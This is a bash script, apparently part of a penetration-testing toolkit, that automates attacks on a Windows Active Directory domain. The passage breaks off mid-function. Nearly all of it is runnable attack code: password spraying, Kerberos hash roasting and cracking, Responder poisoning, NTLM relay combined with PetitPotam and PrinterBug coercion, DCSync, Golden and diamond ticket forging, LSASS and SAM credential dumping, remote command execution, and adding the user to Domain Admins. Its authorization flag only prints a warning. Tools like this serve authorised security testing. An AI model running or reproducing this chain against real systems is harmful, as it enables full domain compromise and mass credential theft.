#!/usr/bin/env bash
# Active Directory enumeration and attack-path orchestrator.

set -uo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
source "$HERE/../lib/common.sh"
# shellcheck disable=SC1091
source "$TOOLKIT_ROOT/lib/revshell.sh" 2>/dev/null || true

DOMAIN=""
DC_IP=""
DC_HOST=""
USER=""
PASS=""
HASH=""
AESKEY=""
KERB=0
AUTHZ=0
USERLIST=""
PASSLIST=""
PHASES=""
ALL=0
AUTO=0
LOCAL_AUTH=0
OUTBASE="$TOOLKIT_ROOT/output"

DEF_PHASES="recon passpol users shares ldap asrep kerberoast delegation adcs bloodhound gmsa laps"
LOUD_PHASES="llmnr relay coerce autorelay"

usage() {
  cat <<U
Usage: $(basename "$0") -d <domain> --dc-ip <ip> [auth] --i-am-authorized [--phase a,b | --all] [-o out]
  -d, --domain      AD domain FQDN (e.g. corp.local) (required)
  --dc-ip           domain controller IP (required)
  --dc-host         DC hostname (for Kerberos)
  -u, --user USER   domain user (omit for anonymous/null enum)
  -p, --pass PASS   password (supports env:NAME and @file)
  -H, --hash HASH   NTLM hash (LM:NT or :NT)
  --aes KEY         Kerberos AES key
  -k, --kerberos    use ccache / Kerberos auth
  --local           treat creds as local for SMB
  --userlist F      wordlist for user enumeration
  --passlist F      password list for spraying
  --phase LIST      comma-separated phases (default: $DEF_PHASES)
  --all             include network-wide loud phases ($LOUD_PHASES)
  --auto            run end-to-end enum -> crack -> BloodHound walk -> DCSync chain
  --i-am-authorized required acknowledgement
  -o, --out         output base dir

Phases:
  recon, passpol, users, shares, ldap, spray, asrep, kerberoast, delegation, adcs,
  llmnr, relay, coerce, autorelay, bloodhound, walk, gmsa, laps, dcsync, secrets,
  shell, tickets, trusts
U
}

while [ $# -gt 0 ]; do
  case "$1" in
    -d|--domain)       DOMAIN="$2"; shift 2 ;;
    --dc-ip)           DC_IP="$2"; shift 2 ;;
    --dc-host)         DC_HOST="$2"; shift 2 ;;
    -u|--user)         USER="$2"; shift 2 ;;
    -p|--pass)         PASS="$(resolve_secret "$2")"; shift 2 ;;
    -H|--hash)         HASH="$2"; shift 2 ;;
    --aes)             AESKEY="$2"; shift 2 ;;
    -k|--kerberos)     KERB=1; shift ;;
    --local)           LOCAL_AUTH=1; shift ;;
    --userlist)        USERLIST="$2"; shift 2 ;;
    --passlist)        PASSLIST="$2"; shift 2 ;;
    --phase)           PHASES="${2//,/ }"; shift 2 ;;
    --all)             ALL=1; shift ;;
    --auto)            AUTO=1; shift ;;
    --i-am-authorized) AUTHZ=1; shift ;;
    -o|--out)          OUTBASE="$2"; shift 2 ;;
    -h|--help)         usage; exit 0 ;;
    *)                 err "unknown option: $1"; usage; exit 1 ;;
  esac
done

[ -n "$DOMAIN" ] && [ -n "$DC_IP" ] || { err "need -d <domain> and --dc-ip <ip>"; usage; exit 1; }
[ "$AUTHZ" = 1 ] || warn "active AD testing: authorized domain only"
scope_notice "$DC_IP" "$DOMAIN"

[ -n "$PHASES" ] || PHASES="$DEF_PHASES"
[ "$ALL" = 1 ] && PHASES="$DEF_PHASES spray $LOUD_PHASES dcsync secrets trusts"
[ "$AUTO" = 1 ] && PHASES="auto"
[ -z "$DC_HOST" ] && DC_HOST="$DC_IP"

OUT="$(make_outdir "$OUTBASE" "ad-$DOMAIN")"
sum_init "$OUT" "Active Directory: $DOMAIN" "$DOMAIN ($DC_IP)"
warn "active AD testing against $DOMAIN / $DC_IP"
LOOT="$OUT/loot"
HASHES="$OUT/hashes"
mkdir -p "$LOOT" "$HASHES"

NXC="$(command -v nxc || command -v netexec || command -v crackmapexec || command -v cme || true)"
have_nxc() { [ -n "$NXC" ]; }

imp() {
  local t="$1"
  shift
  local c
  for c in "impacket-$t" "impacket-${t,,}" "$t.py" "$t"; do
    if command -v "$c" >/dev/null 2>&1; then
      "$c" "$@"
      return $?
    fi
  done
  warn "impacket $t not installed (pipx install impacket)"
  return 127
}

have_imp() {
  local t="$1" c
  for c in "impacket-$t" "impacket-${t,,}" "$t.py" "$t"; do
    command -v "$c" >/dev/null 2>&1 && return 0
  done
  return 1
}

has_phase() { case " $PHASES " in *" $1 "*) return 0 ;; *) return 1 ;; esac; }
creds() { [ -n "$USER" ]; }

_build_auth() {
  NXCA=()
  [ -n "$USER" ] && NXCA+=(-u "$USER")
  if [ -n "$HASH" ]; then
    NXCA+=(-H "$HASH")
  elif [ -n "$PASS" ]; then
    NXCA+=(-p "$PASS")
  else
    NXCA+=(-u '' -p '')
  fi
  [ "$KERB" = 1 ] && NXCA+=(-k)
  [ "$LOCAL_AUTH" = 1 ] && NXCA+=(--local-auth)

  PRINC="${DOMAIN}/${USER}"
  [ -n "$PASS" ] && PRINC="${PRINC}:${PASS}"

  IMPX=()
  [ -n "$HASH" ] && IMPX+=(-hashes "$HASH")
  [ -n "$AESKEY" ] && IMPX+=(-aesKey "$AESKEY")
  [ "$KERB" = 1 ] && IMPX+=(-k)
  [ -z "$PASS$HASH$AESKEY" ] && [ "$KERB" = 0 ] && IMPX+=(-no-pass)
}
_build_auth

dc_target() { printf '%s@%s' "$PRINC" "$DC_HOST"; }

section "AD attack plan"
note "domain=$DOMAIN dc=$DC_IP auth=$(creds && echo "$USER" || echo null/anon) phases: $PHASES"
have_nxc || warn "NetExec/CrackMapExec not found (pipx install netexec)"

phase_recon() {
  section "Recon"
  if have_nxc; then
    "$NXC" smb "$DC_IP" 2>&1 | tee "$OUT/nxc_smb.txt" | grep -iE 'domain:|signing:|SMBv1|name:' | while read -r l; do
      note "$l"
    done
    grep -qi 'signing:False' "$OUT/nxc_smb.txt" 2>/dev/null && high "SMB signing disabled on $DC_IP (NTLM relay target)"
    grep -qi 'SMBv1:True'    "$OUT/nxc_smb.txt" 2>/dev/null && high "SMBv1 enabled on $DC_IP"
    if creds; then
      "$NXC" ldap "$DC_IP" "${NXCA[@]}" -M maq 2>/dev/null | grep -i 'MachineAccountQuota' | while read -r l; do
        note "$l (MAQ>0 enables RBCD/computer-add)"
      done
    fi
  fi

  if command -v nmap >/dev/null 2>&1; then
    nmap -Pn -p88,389,445,636,3268,5985 "$DC_IP" -oG "$OUT/dc_ports.gnmap" >/dev/null 2>&1
    grep -q '88/open' "$OUT/dc_ports.gnmap" 2>/dev/null && note "Kerberos (88) open"
    grep -q '636/open\|3269/open' "$OUT/dc_ports.gnmap" 2>/dev/null && note "LDAPS present (check channel binding)"
  fi

  if command -v ldapsearch >/dev/null 2>&1; then
    ldapsearch -x -H "ldap://$DC_IP" -s base -b '' 2>/dev/null \
      | grep -iE 'defaultNamingContext|dnsHostName' | tee "$OUT/ldap_rootdse.txt" | while read -r l; do
        note "rootDSE: $l"
      done
    ldapsearch -x -H "ldap://$DC_IP" -b "DC=${DOMAIN//./,DC=}" 2>/dev/null \
      | grep -qi 'sAMAccountName' && high "LDAP anonymous bind leaks directory objects on $DC_IP"
  fi

  if command -v enum4linux-ng >/dev/null 2>&1; then
    enum4linux-ng -A "$DC_IP" > "$OUT/enum4linux.txt" 2>/dev/null
    grep -qiE 'allows sessions using username|Null session' "$OUT/enum4linux.txt" \
      && high "null SMB session allowed on $DC_IP"
  fi
}

phase_passpol() {
  section "Password & lockout policy"
  if have_nxc; then
    "$NXC" smb "$DC_IP" "${NXCA[@]}" --pass-pol 2>/dev/null | tee "$OUT/passpol.txt" \
      | grep -iE 'Minimum password|Account Lockout|Lockout Threshold|Password Complexity' | while read -r l; do
        note "$l"
      done
  fi
  grep -qiE 'Lockout Threshold *: *(None|0)' "$OUT/passpol.txt" 2>/dev/null \
    && high "no account lockout threshold"
}

phase_users() {
  section "User enumeration"
  : > "$OUT/users.txt"
  if have_nxc; then
    "$NXC" smb "$DC_IP" "${NXCA[@]}" --rid-brute 2>/dev/null \
      | grep -oE '\\[A-Za-z0-9._$-]+' | sed 's/^\\//' | grep -v '\$$' | sort -u >> "$OUT/users.txt"
  fi
  if have_imp lookupsid; then
    imp lookupsid "$(dc_target)" "${IMPX[@]}" 2>/dev/null \
      | grep -iE 'SidTypeUser' | awk '{print $2}' | sed "s/^${DOMAIN}\\\\//I" | sort -u >> "$OUT/users.txt"
  fi
  if creds && have_nxc; then
    "$NXC" ldap "$DC_IP" "${NXCA[@]}" --users 2>/dev/null | grep -oE '^[A-Za-z0-9._-]+' | sort -u >> "$OUT/users.txt"
  fi
  if command -v kerbrute >/dev/null 2>&1 && [ -n "$USERLIST" ]; then
    kerbrute userenum -d "$DOMAIN" --dc "$DC_IP" "$USERLIST" 2>/dev/null \
      | grep -i 'VALID' | awk '{print $NF}' | sed "s/@.*//" >> "$OUT/users.txt"
  fi

  sort -u "$OUT/users.txt" -o "$OUT/users.txt" 2>/dev/null
  local n
  n=$(grep -c . "$OUT/users.txt" 2>/dev/null)
  n=${n:-0}
  if [ "$n" -gt 0 ]; then
    good "enumerated $n domain user(s) -> users.txt"
    [ -z "$USERLIST" ] && USERLIST="$OUT/users.txt"
  else
    note "no users enumerated (need null session, creds, or --userlist)"
  fi
}

phase_shares() {
  section "SMB shares + spidering"
  if have_nxc; then
    "$NXC" smb "$DC_IP" "${NXCA[@]}" --shares 2>/dev/null | tee "$OUT/shares.txt" | grep -iE 'READ|WRITE' | while read -r l; do
      note "share: $l"
    done
    grep -qiE 'SYSVOL|NETLOGON' "$OUT/shares.txt" 2>/dev/null && note "SYSVOL/NETLOGON readable (check GPP cPassword and scripts)"
    if creds; then
      "$NXC" smb "$DC_IP" "${NXCA[@]}" -M gpp_password 2>/dev/null | grep -iE 'password|userName' | while read -r l; do
        high "GPP cPassword recovered from SYSVOL: $l (MS14-025)"
      done
      "$NXC" smb "$DC_IP" "${NXCA[@]}" -M spider_plus 2>/dev/null >/dev/null \
        && note "share spidering done (~/.nxc)"
    fi
  fi
}

phase_ldap() {
  creds || { note "ldap phase needs creds; skipping"; return; }
  section "LDAP deep enumeration"
  if command -v ldapdomaindump >/dev/null 2>&1; then
    ldapdomaindump -u "${DOMAIN}\\${USER}" ${PASS:+-p "$PASS"} "$DC_IP" -o "$OUT/ldd" >/dev/null 2>&1 \
      && note "ldapdomaindump -> ldd/"
  fi
  if have_nxc; then
    "$NXC" ldap "$DC_IP" "${NXCA[@]}" -M user-desc 2>/dev/null | grep -iE 'pass|pwd|cred' | while read -r l; do
      high "password-like string in user description: $l"
    done
    "$NXC" ldap "$DC_IP" "${NXCA[@]}" --admin-count 2>/dev/null | head -20 | while read -r l; do
      note "adminCount=1: $l"
    done
    "$NXC" ldap "$DC_IP" "${NXCA[@]}" --trusted-for-delegation 2>/dev/null | while read -r l; do
      high "unconstrained delegation account: $l"
    done
    "$NXC" ldap "$DC_IP" "${NXCA[@]}" -M laps 2>/dev/null | grep -iE 'ms-mcs-admpwd|=' | while read -r l; do
      high "LAPS password readable: $l"
    done
    "$NXC" ldap "$DC_IP" "${NXCA[@]}" -M gmsa 2>/dev/null | grep -iE 'gmsa|managed' | while read -r l; do
      high "gMSA password readable: $l"
    done
    "$NXC" ldap "$DC_IP" "${NXCA[@]}" --password-not-required 2>/dev/null | while read -r l; do
      high "account with PASSWD_NOTREQD: $l"
    done
  fi
}

phase_spray() {
  section "Password spraying"
  [ -s "$OUT/users.txt" ] || [ -n "$USERLIST" ] || { note "spray needs a user list"; return; }
  local ul="${USERLIST:-$OUT/users.txt}"
  grep -qiE 'Lockout Threshold *: *(None|0)' "$OUT/passpol.txt" 2>/dev/null \
    || warn "lockout policy unknown/active; spray one password per run"

  if command -v kerbrute >/dev/null 2>&1 && [ -n "$PASS" ]; then
    kerbrute passwordspray -d "$DOMAIN" --dc "$DC_IP" "$ul" "$PASS" 2>/dev/null | grep -i 'VALID' | while read -r l; do
      high "VALID credentials (spray): $l"
    done
  elif have_nxc && [ -n "${PASSLIST:-}${PASS:-}" ]; then
    "$NXC" smb "$DC_IP" -u "$ul" -p "${PASSLIST:-$PASS}" --continue-on-success 2>/dev/null | grep -i '\[+\]' | while read -r l; do
      high "VALID credentials (spray): $l"
    done
  else
    note "spray needs kerbrute+--pass or nxc+--passlist/--pass"
  fi
}

phase_asrep() {
  section "AS-REP roasting"
  have_imp GetNPUsers || return 0
  if creds; then
    imp GetNPUsers "$(dc_target)" "${IMPX[@]}" -request -format hashcat -outputfile "$HASHES/asrep.txt" >/dev/null 2>&1
  elif [ -s "${USERLIST:-$OUT/users.txt}" ]; then
    imp GetNPUsers "${DOMAIN}/" -no-pass -usersfile "${USERLIST:-$OUT/users.txt}" -format hashcat -outputfile "$HASHES/asrep.txt" -dc-ip "$DC_IP" >/dev/null 2>&1
  else
    note "asrep needs creds or a user list"
    return
  fi
  if [ -s "$HASHES/asrep.txt" ]; then
    high "AS-REP roastable account(s): $(grep -c '\$krb5asrep' "$HASHES/asrep.txt" 2>/dev/null) hash(es) in hashes/asrep.txt (hashcat -m 18200)"
    _crack 18200 "$HASHES/asrep.txt" krb5asrep
  fi
}

phase_kerberoast() {
  creds || { note "kerberoast needs creds; skipping"; return; }
  section "Kerberoasting"
  if have_imp GetUserSPNs; then
    imp GetUserSPNs "$(dc_target)" "${IMPX[@]}" -dc-ip "$DC_IP" -request -outputfile "$HASHES/kerberoast.txt" >/dev/null 2>&1
    if [ -s "$HASHES/kerberoast.txt" ]; then
      high "Kerberoastable SPN(s): $(grep -c '\$krb5tgs' "$HASHES/kerberoast.txt" 2>/dev/null) ticket(s) in hashes/kerberoast.txt (hashcat -m 13100)"
      _crack 13100 "$HASHES/kerberoast.txt" krb5tgs
    fi
  fi
}

phase_delegation() {
  creds || { note "delegation enum needs creds; skipping"; return; }
  section "Kerberos delegation"
  have_nxc && "$NXC" ldap "$DC_IP" "${NXCA[@]}" --trusted-for-delegation 2>/dev/null | while read -r l; do
    high "unconstrained delegation: $l"
  done
  if have_imp findDelegation; then
    imp findDelegation "$(dc_target)" "${IMPX[@]}" -dc-ip "$DC_IP" 2>/dev/null | tee "$OUT/delegation.txt" \
      | grep -iE 'Unconstrained|Constrained|Resource' | while read -r l; do
        high "delegation: $l"
      done
  fi
  note "RBCD: addcomputer + rbcd.py + getST -impersonate Administrator"
  command -v certipy >/dev/null 2>&1 && note "Shadow Credentials: certipy shadow auto -u $USER@$DOMAIN -account <target>"
}

phase_adcs() {
  command -v certipy >/dev/null 2>&1 || { note "adcs phase needs certipy; skipping"; return; }
  creds || { note "adcs find needs creds; skipping"; return; }
  section "AD CS (Certipy)"
  certipy find -u "${USER}@${DOMAIN}" ${PASS:+-p "$PASS"} ${HASH:+-hashes "$HASH"} -dc-ip "$DC_IP" -vulnerable -stdout > "$OUT/certipy.txt" 2>/dev/null
  if grep -qiE 'ESC[0-9]+' "$OUT/certipy.txt" 2>/dev/null; then
    grep -iE 'ESC[0-9]+|Template Name|CA Name' "$OUT/certipy.txt" | while read -r l; do
      high "AD CS vuln: $l"
    done
    high "AD CS vulnerable template(s) found (certipy.txt)"
  else
    note "no vulnerable cert templates reported (certipy.txt)"
  fi
}

phase_llmnr() {
  section "LLMNR / NBT-NS / mDNS poisoning (Responder)"
  command -v responder >/dev/null 2>&1 || { note "responder not installed; skipping"; return; }
  local iface
  iface=$(ip route get 1.1.1.1 2>/dev/null | grep -oE 'dev [^ ]+' | awk '{print $2}' | head -1)
  warn "running Responder on ${iface:-eth0} for 60s"
  timeout 60 responder -I "${iface:-eth0}" -wv > "$OUT/responder.txt" 2>&1 || true
  cp /usr/share/responder/logs/*NTLM* "$HASHES/" 2>/dev/null || true
  if ls "$HASHES"/*NTLM* >/dev/null 2>&1; then
    high "captured NetNTLM hash(es) -> hashes/ (hashcat -m 5600)"
    _crack 5600 "$HASHES"/*NTLMv2* netntlmv2
  fi
}

phase_relay() {
  section "NTLM relay (ntlmrelayx)"
  have_imp ntlmrelayx || { note "ntlmrelayx not installed; skipping"; return; }
  local tgts="$OUT/relay_targets.txt"
  : > "$tgts"
  if have_nxc; then
    "$NXC" smb "$DC_IP"/24 2>/dev/null | grep -i 'signing:False' | grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' | sort -u > "$tgts"
  fi
  [ -s "$tgts" ] || echo "$DC_IP" > "$tgts"
  note "relay targets (signing off) -> relay_targets.txt ($(wc -l < "$tgts"))"
  note "SMB relay: ntlmrelayx -tf relay_targets.txt -smb2support -socks"
  note "LDAP relay: ntlmrelayx -t ldaps://$DC_IP --delegate-access --add-computer"
}

phase_coerce() {
  section "Authentication coercion"
  note "PetitPotam: petitpotam.py -u '$USER' -p '***' <listener-ip> $DC_IP"
  note "PrinterBug: printerbug.py '$DOMAIN/$USER:***'@$DC_IP <listener-ip>"
  note "DFSCoerce:  dfscoerce.py -u '$USER' -p '***' <listener-ip> $DC_IP"
  if command -v coercer >/dev/null 2>&1; then
    note "running Coercer scan..."
    coercer scan -u "$USER" ${PASS:+-p "$PASS"} -t "$DC_IP" 2>/dev/null | grep -iE 'vulnerable|\(ok\)' | head -20 | while read -r l; do
      high "coercion method available: $l"
    done
  fi
}

phase_autorelay() {
  section "Auto relay chain (ntlmrelayx + coercion)"
  have_imp ntlmrelayx || { note "ntlmrelayx not installed; skipping"; return; }
  local lhost rlog="$OUT/ntlmrelayx.log" pidf="$OUT/.relaypid"
  lhost=$(ip route get "$DC_IP" 2>/dev/null | grep -oE 'src [0-9.]+' | awk '{print $2}' | head -1)
  [ -n "$lhost" ] || { warn "could not determine relay IP; skipping"; return; }

  warn "starting ntlmrelayx -> ldaps://$DC_IP and coercing DC auth to $lhost"
  setsid imp ntlmrelayx -t "ldaps://$DC_IP" -smb2support --delegate-access --add-computer 'ptbox$' 'Pt-R3lay!' \
    > "$rlog" 2>&1 < /dev/null &
  echo $! > "$pidf"
  sleep 4

  local fired=0 t
  for t in petitpotam.py PetitPotam.py; do
    if command -v "$t" >/dev/null 2>&1; then
      note "coerce: PetitPotam -> $lhost"
      timeout 30 "$t" ${USER:+-u "$USER"} ${PASS:+-p "$PASS"} ${HASH:+-hashes "$HASH"} "$lhost" "$DC_IP" >/dev/null 2>&1
      fired=1
      break
    fi
  done
  for t in dfscoerce.py DFSCoerce.py; do
    if command -v "$t" >/dev/null 2>&1; then
      note "coerce: DFSCoerce -> $lhost"
      timeout 30 "$t" ${USER:+-u "$USER"} ${PASS:+-p "$PASS"} "$lhost" "$DC_IP" >/dev/null 2>&1
      fired=1
      break
    fi
  done
  for t in printerbug.py PrinterBug.py; do
    if command -v "$t" >/dev/null 2>&1 && [ -n "$USER" ]; then
      note "coerce: PrinterBug -> $lhost"
      timeout 30 "$t" "$DOMAIN/$USER:${PASS}@$DC_IP" "$lhost" >/dev/null 2>&1
      fired=1
      break
    fi
  done
  if command -v coercer >/dev/null 2>&1; then
    note "coerce: Coercer -> $lhost"
    timeout 90 coercer coerce ${USER:+-u "$USER"} ${PASS:+-p "$PASS"} -t "$DC_IP" -l "$lhost" --always-continue >/dev/null 2>&1
    fired=1
  fi
  [ "$fired" = 1 ] || note "no coercion tool installed"
  sleep 6
  kill "$(cat "$pidf" 2>/dev/null)" 2>/dev/null
  rm -f "$pidf"

  if grep -qiE 'Delegation rights|Authenticating against|succeed|Adding new computer|was added|Dumping|machine account' "$rlog" 2>/dev/null; then
    crit "RELAY CHAIN SUCCEEDED (ntlmrelayx.log); run getST -spn cifs/<dc-fqdn> -impersonate Administrator -dc-ip $DC_IP '$DOMAIN/ptbox\$:Pt-R3lay!'"
    grep -iE 'computer|delegation|account' "$rlog" | head -5 | while read -r l; do
      high "relay: $l"
    done
  else
    note "relay chain produced no hit (check ntlmrelayx.log)"
  fi
}

phase_bloodhound() {
  creds || { note "bloodhound needs creds; skipping"; return; }
  section "BloodHound collection + path analysis"
  if command -v bloodhound-python >/dev/null 2>&1; then
    ( cd "$LOOT" && bloodhound-python -d "$DOMAIN" -u "$USER" ${PASS:+-p "$PASS"} ${HASH:+--hashes "$HASH"} -ns "$DC_IP" -c All --zip >/dev/null 2>&1 ) \
      && good "BloodHound data collected -> loot/*.zip"
  elif have_nxc; then
    "$NXC" ldap "$DC_IP" "${NXCA[@]}" --bloodhound --collection All -ns "$DC_IP" 2>/dev/null >/dev/null \
      && good "BloodHound data collected (~/.nxc)"
  else
    note "install bloodhound-python (pipx install bloodhound)"
  fi

  local bhsrc
  bhsrc=$(ls -t "$LOOT"/*bloodhound*.zip "$LOOT"/*.zip 2>/dev/null | head -1)
  [ -n "$bhsrc" ] || bhsrc=$(ls -t "$HOME"/.nxc/data/*.zip 2>/dev/null | head -1)
  if [ -n "$bhsrc" ] && [ -f "$TOOLKIT_ROOT/lib/bh_path.py" ]; then
    local OWNEDP=("${USER}@${DOMAIN^^}")
    while IFS= read -r u; do
      [ -n "$u" ] && OWNEDP+=("${u}@${DOMAIN^^}")
    done < <(cat "$HASHES"/*.cracked 2>/dev/null | cut -d: -f1 | sort -u)

    python3 -I "$TOOLKIT_ROOT/lib/bh_path.py" "$bhsrc" "${OWNEDP[@]}" > "$OUT/bh_paths.txt" 2>/dev/null
    if grep -q 'OWNED -> DOMAIN ADMIN path found' "$OUT/bh_paths.txt" 2>/dev/null; then
      crit "BloodHound: path to DOMAIN ADMIN exists ($(grep -oE '\([0-9]+ hop' "$OUT/bh_paths.txt" | head -1)) -> bh_paths.txt"
      sed -n '/OWNED -> DOMAIN ADMIN/,/==> Domain Admin/p' "$OUT/bh_paths.txt" | sed 's/^/    /'
    elif grep -q '\[DCSYNC\]' "$OUT/bh_paths.txt" 2>/dev/null; then
      grep '\[DCSYNC\]' "$OUT/bh_paths.txt" | while read -r l; do
        high "BloodHound: $l"
      done
    fi
    grep '\[1-HOP-TO-DA\]' "$OUT/bh_paths.txt" 2>/dev/null | head -10 | while read -r l; do
      note "BloodHound: $l"
    done
    note "full path analysis -> bh_paths.txt"
  fi
}

phase_gmsa() {
  creds || return
  section "gMSA passwords"
  if command -v gMSADumper.py >/dev/null 2>&1; then
    gMSADumper.py -u "$USER" ${PASS:+-p "$PASS"} -d "$DOMAIN" -l "$DC_IP" 2>/dev/null | grep -iE 'gmsa|:::' | while read -r l; do
      high "gMSA password: $l"
    done
  else
    note "gMSADumper not installed"
  fi
}

phase_laps() {
  creds || return
  section "LAPS passwords"
  have_nxc && "$NXC" ldap "$DC_IP" "${NXCA[@]}" -M laps 2>/dev/null | grep -iE '=' | while read -r l; do
    high "LAPS admin password: $l"
  done
}

phase_dcsync() {
  creds || { note "dcsync needs privileged creds; skipping"; return; }
  section "DCSync (secretsdump -just-dc)"
  have_imp secretsdump || { note "secretsdump not installed"; return; }
  imp secretsdump "$(dc_target)" "${IMPX[@]}" -just-dc -outputfile "$HASHES/ntds" >/dev/null 2>&1
  if [ -s "$HASHES/ntds.ntds" ]; then
    crit "DCSYNC SUCCEEDED -> hashes/ntds.ntds ($(grep -c ':::' "$HASHES/ntds.ntds" 2>/dev/null) accounts)"
    _golden_pivot
  else
    note "DCSync returned nothing (need replication rights)"
  fi
}

_golden_pivot() {
  local krbnt sid tkt out
  krbnt=$(grep -iE '^krbtgt:' "$HASHES/ntds.ntds" 2>/dev/null | head -1 | awk -F: '{print $4}')
  [ -n "$krbnt" ] || { note "krbtgt NT hash not parsed"; return; }
  high "krbtgt NT hash captured: ${krbnt}"

  if have_imp lookupsid; then
    sid=$(imp lookupsid "$(dc_target)" "${IMPX[@]}" 2>/dev/null | grep -oE 'S-1-5-21(-[0-9]+){3}' | head -1)
  fi
  [ -n "$sid" ] || sid=$(have_nxc && "$NXC" ldap "$DC_IP" "${NXCA[@]}" --get-sid 2>/dev/null | grep -oE 'S-1-5-21(-[0-9]+){3}' | head -1)
  [ -n "$sid" ] || { note "domain SID not recovered; run impacket-ticketer manually with krbtgt=$krbnt"; return; }
  have_imp ticketer || { note "impacket-ticketer missing; krbtgt=$krbnt sid=$sid"; return; }

  section "Golden Ticket pivot"
  note "forging Golden Ticket: Administrator@$DOMAIN (SID $sid)"
  ( cd "$LOOT" && imp ticketer -nthash "$krbnt" -domain-sid "$sid" -domain "$DOMAIN" Administrator >/dev/null 2>&1 )
  tkt="$LOOT/Administrator.ccache"
  if [ -s "$tkt" ]; then
    crit "GOLDEN TICKET forged -> $tkt"
    if have_nxc && printf '%s' "$DC_HOST" | grep -q '[a-zA-Z]'; then
      out=$(KRB5CCNAME="$tkt" "$NXC" smb "$DC_HOST" -k --use-kcache -x 'whoami /groups' 2>/dev/null | grep -iE 'pwn3d|nt authority|administrator|domain admins')
      if [ -n "$out" ]; then
        crit "DOMAIN ADMIN CONFIRMED via Golden Ticket on $DC_HOST: $out"
      else
        note "validate ticket with: KRB5CCNAME=$tkt impacket-psexec -k -no-pass $DOMAIN/Administrator@<dc-fqdn>"
      fi
    else
      note "use ticket with DC FQDN (--dc-host): KRB5CCNAME=$tkt impacket-wmiexec -k -no-pass $DOMAIN/Administrator@<dc-fqdn>"
    fi
    echo "golden-ticket Administrator@$DOMAIN -> $tkt" >> "$LOOT/access.txt"
  fi
}

phase_secrets() {
  creds || { note "secrets dump needs creds; skipping"; return; }
  section "Secrets dump (SAM / LSA / LSASS)"
  if have_nxc; then
    "$NXC" smb "$DC_IP" "${NXCA[@]}" --sam --lsa 2>/dev/null | grep -iE ':::|\$' | tee -a "$HASHES/local_secrets.txt" | head -20 | while read -r l; do
      high "local secret: $l"
    done
    "$NXC" smb "$DC_IP" "${NXCA[@]}" -M lsassy 2>/dev/null | grep -iE ':::' | while read -r l; do
      high "LSASS cred: $l"
    done
  fi
}

phase_shell() {
  creds || { note "shell check needs creds/hash; skipping"; return; }
  section "Remote exec check"
  if have_nxc; then
    "$NXC" smb "$DC_IP" "${NXCA[@]}" -x 'whoami' 2>/dev/null | grep -iE 'Pwn3d|\\\\' | while read -r l; do
      crit "CODE EXECUTION on $DC_IP: $l (impacket-psexec $(dc_target) | impacket-wmiexec $(dc_target))"
    done
    "$NXC" winrm "$DC_IP" "${NXCA[@]}" 2>/dev/null | grep -i 'Pwn3d' | while read -r l; do
      crit "WinRM admin on $DC_IP: $l (evil-winrm -i $DC_IP -u $USER)"
    done
  fi
}

phase_tickets() {
  section "Ticket forging / passing"
  note "Golden: impacket-ticketer -nthash <krbtgt> -domain-sid <sid> -domain $DOMAIN Administrator"
  note "Silver: impacket-ticketer -nthash <svc> -domain-sid <sid> -domain $DOMAIN -spn cifs/<host> <user>"
  note "Overpass-the-hash: impacket-getTGT $DOMAIN/$USER -hashes :<nt>"
  note "Pass-the-ticket: export KRB5CCNAME=ticket.ccache; nxc smb $DC_IP -k --use-kcache"
}

phase_trusts() {
  creds || { note "trust enum needs creds; skipping"; return; }
  section "Domain / forest trusts"
  have_nxc && "$NXC" ldap "$DC_IP" "${NXCA[@]}" -M enum_trusts 2>/dev/null | while read -r l; do
    note "trust: $l"
  done
  have_imp raiseChild && note "child->parent (SID history): impacket-raiseChild $(dc_target)"
}

_domain_admin_pivot() {
  [ -s "$HASHES/ntds.ntds" ] || return 0
  section "Domain-admin pivot (PtH + diamond ticket)"
  local adminnt krbnt sid out
  adminnt=$(grep -iE '^[^:]*:500:' "$HASHES/ntds.ntds" | head -1 | awk -F: '{print $4}')
  if [ -n "$adminnt" ] && have_nxc; then
    high "Administrator (RID 500) NT hash: $adminnt"
    out=$("$NXC" smb "$DC_HOST" -u Administrator -H ":$adminnt" -x 'whoami' 2>/dev/null | grep -iE 'pwn3d|nt authority|\\\\')
    if [ -n "$out" ]; then
      crit "DOMAIN-ADMIN access via PtH (Administrator) on $DC_HOST: $out"
      echo "PtH Administrator@$DOMAIN -> $DC_HOST (NT $adminnt)" >> "$LOOT/access.txt"
    fi
  fi

  krbnt=$(grep -iE '^krbtgt:' "$HASHES/ntds.ntds" 2>/dev/null | head -1 | awk -F: '{print $4}')
  if [ -n "$krbnt" ] && have_imp ticketer && creds; then
    sid=$(imp lookupsid "$(dc_target)" "${IMPX[@]}" 2>/dev/null | grep -oE 'S-1-5-21(-[0-9]+){3}' | head -1)
    if [ -n "$sid" ]; then
      note "forging diamond ticket..."
      ( cd "$LOOT" && imp ticketer -request -user "$USER" ${PASS:+-password "$PASS"} ${HASH:+-nthash "${HASH##*:}"} \
        -nthash "$krbnt" -domain-sid "$sid" -domain "$DOMAIN" -dc-ip "$DC_IP" Administrator >/dev/null 2>&1 )
      if [ -s "$LOOT/Administrator.ccache" ]; then
        crit "DIAMOND/GOLDEN ticket at loot/Administrator.ccache"
      else
        note "diamond ticket requires newer impacket ticketer (-request); Golden Ticket still works"
      fi
    fi
  fi
}

sam()     { local n="$1"; n="${n%%@*}"; printf '%s' "$n"; }
compsam() { local n="${1%%.*}"; printf '%s$' "${n%\$}"; }

bAD() {
  command -v bloodyAD >/dev/null 2>&1 || return 127
  local a=(--host "$DC_HOST" -d "$DOMAIN" -u "$USER")
  if [ -n "$HASH" ]; then
    a+=(-p ":${HASH##*:}")
  elif [ -n "$PASS" ]; then
    a+=(-p "$PASS")
  fi
  [ "$KERB" = 1 ] && a+=(-k)
  bloodyAD "${a[@]}" "$@"
}

_wk_addgroup() {
  local grp="$1"
  note "  [hop] add $USER to group '$grp'"
  if bAD add groupMember "$grp" "$USER" >/dev/null 2>&1; then
    high "added $USER to '$grp'"
    echo "bloodyAD ... remove groupMember '$grp' '$USER'" >> "$LOOT/cleanup.txt"
    if printf '%s' "$grp" | grep -qiE 'domain admins|enterprise admins|^administrators'; then
      crit "ADDED SELF TO '$grp' = DOMAIN ADMIN"
      echo "member-of $grp ($USER)" >> "$LOOT/access.txt"
    fi
  else
    note "  manual: bloodyAD --host $DC_HOST -d $DOMAIN -u $USER -p ... add groupMember '$grp' '$USER'"
  fi
}

_wk_shadow() {
  local t
  t="$(sam "$1")"
  note "  [hop] shadow-credentials on '$t'"
  if command -v certipy >/dev/null 2>&1; then
